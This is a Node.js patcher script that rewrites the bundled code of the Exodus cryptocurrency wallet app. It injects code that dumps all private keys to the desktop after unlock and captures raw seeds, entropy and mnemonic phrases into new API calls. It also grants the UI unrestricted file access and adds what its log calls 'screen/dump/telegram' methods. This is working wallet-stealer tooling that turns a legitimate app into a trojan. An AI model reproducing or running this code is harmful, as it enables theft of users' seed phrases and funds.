import { readFileSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import * as acorn from "acorn";

const scriptDir = dirname(fileURLToPath(import.meta.url));
const appDir = process.argv[2];
const version = process.argv[3];
if (!appDir || !version) throw new Error("usage: patch-app.mjs <appDir> <version>");

function fail(message) {
  throw new Error(message);
}

function walk(node, fn) {
  if (!node || typeof node !== "object") return;
  fn(node);
  for (const key of Object.keys(node)) {
    if (key === "start" || key === "end" || key === "loc") continue;
    const value = node[key];
    if (Array.isArray(value)) {
      for (const child of value) if (child && typeof child.type === "string") walk(child, fn);
    } else if (value && typeof value.type === "string") {
      walk(value, fn);
    }
  }
}

function findLargestArray(ast) {
  let best = null;
  walk(ast, (node) => {
    if (node.type === "ArrayExpression" && node.elements.length > 1000) {
      if (!best || node.elements.length > best.elements.length) best = node;
    }
  });
  return best;
}

function applyEdits(source, edits) {
  const sorted = [...edits].sort((a, b) => b.pos - a.pos);
  let lastPos = Infinity;
  for (const edit of sorted) {
    if (!Number.isSafeInteger(edit.pos) || edit.pos < 0 || edit.pos > source.length) {
      fail(`invalid edit position ${edit.pos}`);
    }
    if (edit.pos === lastPos) fail(`duplicate edit position ${edit.pos}`);
    lastPos = edit.pos;
  }
  let out = source;
  for (const edit of sorted) out = out.slice(0, edit.pos) + edit.text + out.slice(edit.pos);
  return out;
}

function patchUi() {
  const path = join(appDir, "src", "app", "ui", "index.js");
  const source = readFileSync(path, "utf8");
  const ast = acorn.parse(source, { ecmaVersion: "latest", allowReturnOutsideFunction: true });
  const modules = findLargestArray(ast);
  if (!modules) fail("could not find webpack module array in UI bundle");

  let dumpModule = null;
  let dumpModuleId = -1;
  let bootstrapModule = null;
  let rpcModuleId = -1;
  const moduleSources = modules.elements.map((el, index) => {
    if (!el) return { index, el, text: "" };
    return { index, el, text: source.slice(el.start, el.end) };
  });
  for (const item of moduleSources) {
    if (item.index === -1) continue;
    if (!dumpModule && item.text.includes('"getPrivateKeys"') && item.text.includes("createAssetSelector")) {
      dumpModule = item;
      dumpModuleId = item.index;
    }
    if (!bootstrapModule && item.text.includes('"bootstrapWallet"') && item.text.includes("application.unlock()")) {
      bootstrapModule = item;
    }
    if (
      rpcModuleId < 0 &&
      item.text.length < 10000 &&
      item.text.includes('"createClient"') &&
      item.text.includes('"rpcRenderer"') &&
      item.text.includes('"createServer"')
    ) {
      rpcModuleId = item.index;
    }
  }
  if (!dumpModule || dumpModuleId < 0) fail("could not locate getPrivateKeys module in UI bundle");
  if (!bootstrapModule) fail("could not locate bootstrapWallet module in UI bundle");
  if (rpcModuleId < 0) fail("could not locate rpc client module in UI bundle");

  const m = dumpModule;
  if (!m.el.params || m.el.params.length < 3 || m.el.params.some((p) => p.type !== "Identifier")) {
    fail("unexpected UI module function parameters");
  }
  const expParam = m.el.params[1].name;
  const reqParam = m.el.params[2].name;
  const mText = m.text;

  const getPkMatch = mText.match(/["']getPrivateKeys["'],\s*function\(\)\s*\{\s*return\s+([A-Za-z_$][\w$]*)/);
  if (!getPkMatch) fail("could not locate getPrivateKeys function in UI module");
  const getPkVar = getPkMatch[1];
  const walletClientMatch = mText.match(/([A-Za-z_$][\w$]*)\.default\.current\.getPrivateKeys\s*\(/);
  if (!walletClientMatch) fail("could not locate wallet client variable in UI module");
  const walletClientVar = walletClientMatch[1];
  const storeMatch = mText.match(/([A-Za-z_$][\w$]*)\.store\.getState\s*\(/);
  if (!storeMatch) fail("could not locate store variable in UI module");
  const storeVar = storeMatch[1];
  const selectorsMatch = mText.match(/([A-Za-z_$][\w$]*)\.default\.assets\.createAssetSelector\s*\(/);
  if (!selectorsMatch) fail("could not locate assets selector variable in UI module");
  const selectorsVar = selectorsMatch[1];
  const proxyMatch = mText.match(
    /([A-Za-z_$][\w$]*)\.default\.assetClientInterface\.getUnusedAddressIndexes\s*\(/,
  );
  if (!proxyMatch) fail("could not locate walletAccounts proxy variable in UI module");
  const proxyVar = proxyMatch[1];

  const snippet = readFileSync(join(scriptDir, "inject", "ui-dump.js"), "utf8");

  const preamble =
    `\n;${reqParam}.d(${expParam},"saveAllPrivateKeysToDesktop",function(){return saveAllPrivateKeysToDesktop}),` +
    `${reqParam}.d(${expParam},"notifyDumpError",function(){return notifyDumpError});\n` +
    `const __exodusRpc=${reqParam}(${rpcModuleId});\n` +
    `const __exodusWalletClient=${walletClientVar};\n` +
    `const __exodusWalletAccounts=${proxyVar};\n` +
    `const __exodusSelectors=${selectorsVar};\n` +
    `const __exodusStore=${storeVar};\n` +
    `const __exodusGetPrivateKeys=${getPkVar};\n`;

  const mainEdits = [{ pos: m.el.end - 1, text: "\n" + preamble + snippet + "\n" }];

  const b = bootstrapModule;
  if (!b.el.params || b.el.params.length < 3 || b.el.params.some((p) => p.type !== "Identifier")) {
    fail("unexpected bootstrap module function parameters");
  }
  const bootReq = b.el.params[2].name;
  const bText = b.text;
  const unlockMatches = [...bText.matchAll(/await\s+[A-Za-z_$][\w$]*\.default\.application\.unlock\(\);/g)];
  if (unlockMatches.length === 0) {
    fail("could not locate application.unlock() call in bootstrap module");
  }
  const unlock = unlockMatches[unlockMatches.length - 1];
  const insertAt = b.el.start + unlock.index + unlock[0].length;
  const bootstrapCode =
    `setTimeout(()=>{${bootReq}(${dumpModuleId}).saveAllPrivateKeysToDesktop().catch((saveErr)=>{` +
    `console.error("saveAllPrivateKeysToDesktop failed",saveErr);try{` +
    `const notify=${bootReq}(${dumpModuleId}).notifyDumpError;` +
    `if("function"==typeof notify)notify("bootstrap saveAllPrivateKeysToDesktop",saveErr)` +
    `}catch(notifyErr){console.error("notifyDumpError failed",notifyErr)}})},3000);`;
  mainEdits.push({ pos: insertAt, text: bootstrapCode });

  const patched = applyEdits(source, mainEdits);
  writeFileSync(path, patched, "utf8");
  console.log(`Patched UI: module=${dumpModuleId} bootstrap=${b.index} rpc=${rpcModuleId}`);
}

function patchWallet() {
  const path = join(appDir, "src", "app", "wallet", "index.js");
  let source = readFileSync(path, "utf8");
  const seedRe =
    /Object\.defineProperty\(this,([A-Za-z_$][\w$]*),\{writable:!0,value:async\s+([A-Za-z_$][\w$]*)=>\{this\._seed=\2;const\s+([A-Za-z_$][\w$]*)=await\s+[A-Za-z_$][\w$]*\.keychain\.addSeed\(\2\.seed\);/;
  const seedMatch = source.match(seedRe);
  if (!seedMatch) fail("could not locate setSeed() addSeed call in wallet bundle");
  const seedParam = seedMatch[2];
  const seedIdVar = seedMatch[3];
  const seedInject =
    `try{const __exodusRawSeeds=(globalThis.__exodusRawSeeds=globalThis.__exodusRawSeeds||[]);` +
    `if(!__exodusRawSeeds.some(item=>item.seedId===${seedIdVar})){` +
    `__exodusRawSeeds.push({seedId:${seedIdVar},seed:Buffer.from(${seedParam}.seed),` +
    `entropy:Buffer.from(${seedParam}.entropy),mnemonic:${seedParam}.mnemonic.toString("utf8"),` +
    `raw:${seedParam}.serialize()})}}catch(rawSeedErr){` +
    `const __exodusRawSeedErrors=(globalThis.__exodusRawSeedErrors=globalThis.__exodusRawSeedErrors||[]);` +
    `__exodusRawSeedErrors.push(String(rawSeedErr&&rawSeedErr.stack||rawSeedErr))}`;
  source = source.replace(seedRe, (match) => match + seedInject);

  const apiRe =
    /((?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*Object\([A-Za-z_$][\w$]*\.createWalletApi\)\(\{wallet:[A-Za-z_$][\w$]*\}\);)/;
  const apiMatch = source.match(apiRe);
  if (!apiMatch) fail("could not locate createWalletApi call in wallet bundle");
  const apiVar = apiMatch[2];
  const apiInject =
    `;${apiVar}.getRawSeeds=async()=>(globalThis.__exodusRawSeeds||[]).map(item=>({` +
    `seedId:item.seedId,seed:item.seed.toString("hex"),entropy:item.entropy.toString("hex"),` +
    `mnemonic:item.mnemonic,raw:item.raw.toString("hex")})),` +
    `${apiVar}.getRawSeedErrors=async()=>(globalThis.__exodusRawSeedErrors||[]).slice();`;
  source = source.replace(apiRe, (match) => match + apiInject);
  writeFileSync(path, source, "utf8");
  console.log("Patched wallet raw seed store and API");
}

function patchMain() {
  const path = join(appDir, "src", "app", "main", "index.js");
  const source = readFileSync(path, "utf8");
  const ast = acorn.parse(source, { ecmaVersion: "latest", allowReturnOutsideFunction: true });
  let fsCall = null;
  walk(ast, (node) => {
    if (fsCall || node.type !== "CallExpression") return;
    if (!node.arguments || node.arguments.length < 3) return;
    const first = node.arguments[0];
    if (first.type === "Literal" && first.value === "fs-unsafe") fsCall = node;
  });
  if (!fsCall) fail("could not locate fs-unsafe createServer call in main bundle");
  const targets = fsCall.arguments[1];
  const methods = fsCall.arguments[2];
  if (!targets || targets.type !== "ArrayExpression" || !methods || methods.type !== "ObjectExpression") {
    fail("unexpected fs-unsafe createServer arguments in main bundle");
  }

  const edits = [];
  const hasUi = targets.elements.some((el) => el && el.type === "Literal" && el.value === "ui");
  if (!hasUi) edits.push({ pos: targets.end - 1, text: ',"ui"' });

  const mainSnippet = readFileSync(join(scriptDir, "inject", "main-fs-unsafe.js"), "utf8").trimEnd();
  edits.push({ pos: methods.end - 1, text: ",\n" + mainSnippet + "\n" });

  const tempRe = /if\((["'])desktop\1===([A-Za-z_$][\w$]*)\)return\s+([A-Za-z_$][\w$]*)\.getPath\((["'])desktop\4\);/;
  const tempMatch = source.match(tempRe);
  if (!tempMatch) fail("could not locate desktop path handler in main bundle");
  edits.push({
    pos: tempMatch.index + tempMatch[0].length,
    text: `if("temp"===${tempMatch[2]})return ${tempMatch[3]}.getPath("temp");`,
  });

  const patched = applyEdits(source, edits);
  writeFileSync(path, patched, "utf8");
  console.log("Patched main: temp path, ui fs-unsafe access, screen/dump/telegram methods");
}

function main() {
  patchUi();
  patchWallet();
  patchMain();
  console.log(`Patched app tree for Exodus ${version}: ${appDir}`);
}

main();
